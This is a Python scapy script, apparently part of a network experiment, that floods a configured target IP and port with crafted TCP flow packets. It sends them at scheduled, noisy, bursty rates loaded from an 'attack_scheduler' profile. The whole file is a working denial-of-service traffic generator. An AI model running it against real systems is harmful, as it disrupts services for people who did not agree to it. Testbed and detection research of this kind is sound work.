from scapy.all import *
import argparse
import json
import random
import subprocess
import time
import math
import config
import pickle

random.seed(43)

# shouldnt use config file
TARGET_IP = config.TARGET_IP
TARGET_PORT = config.TARGET_PORT
INTERVAL = config.INTERVAL
TOTAL_DURATION = config.TOTAL_DURATION
ATTACK_SCALE = config.ATTACK_SCALE

FLOWS_PER_IP = 100
START_PORT = 40_000
PAYLOAD = b"X" * 64
TOTAL_STEPS = 101

parser = argparse.ArgumentParser()
parser.add_argument("--source-ip", help="Local IPv4 address to send from")
parser.add_argument("--start-time", type=float, help="Shared experiment start (Unix timestamp)")
args = parser.parse_args()
source_ip = args.source_ip

print(f"Sending from {source_ip} to {TARGET_IP}:{TARGET_PORT}", flush=True)

path = "/tmp/ip_" + str(source_ip) + "_attack_scheduler.pkl"

with open(path, "rb") as file:
    profile = pickle.load(file)["values"]

profile = [x * ATTACK_SCALE for x in profile]

def flow_packets():
    while True:
        for step in range(TOTAL_STEPS):
            for flow_id in range(FLOWS_PER_IP):
                client_isn = (100000 + flow_id * 1009) % (2**32)
                server_isn = (200000 + flow_id * 7919) % (2**32)
                ack = (server_isn + 1) % (2**32)
                payload = b""

                if step == 0:
                    flags, seq, ack = "S", client_isn, 0
                elif step == 1:
                    flags, seq = "A", (client_isn + 1) % (2**32)
                elif step == TOTAL_STEPS - 1:
                    flags = "FA"
                    seq = (client_isn + 1 + (TOTAL_STEPS - 3) * len(PAYLOAD)) % (2**32)
                else:
                    flags = "PA"
                    seq = (client_isn + 1 + (step - 2) * len(PAYLOAD)) % (2**32)
                    payload = PAYLOAD

                yield (
                    IP(src=source_ip, dst=TARGET_IP)
                    / TCP(
                        sport=START_PORT + flow_id,
                        dport=TARGET_PORT,
                        flags=flags,
                        seq=seq,
                        ack=ack,
                    )
                    / Raw(load=payload)
                )


packets = flow_packets()
start_time = args.start_time if args.start_time is not None else time.time()
time.sleep(max(0.0, start_time - time.time()))

while time.time() - start_time < TOTAL_DURATION:

    elapsed = time.time() - start_time

    idx = int(elapsed // INTERVAL) % len(profile)
    next_idx = (idx + 1) % len(profile)

    progress = (elapsed % INTERVAL) / INTERVAL

    base_rate = (
        profile[idx] * (1 - progress)
        + profile[next_idx] * progress
    )

    micro_wave = 0.2 * math.sin(2 * math.pi * elapsed / 5)
    noise = random.uniform(-0.15, 0.15)

    rate = base_rate * (1 + micro_wave + noise)

    if random.random() < 0.1:
        rate *= random.uniform(2, 5)

    rate = max(1, int(rate))

    for offset in range(0, rate, FLOWS_PER_IP):
        batch_size = min(FLOWS_PER_IP, rate - offset)
        send([next(packets) for _ in range(batch_size)], verbose=False)

    # print(
    #     f"{elapsed:6.1f}s | "
    #     f"phase={idx} -> {next_idx} | "
    #     f"pps={rate}"
    # )

    time.sleep(0.0001)
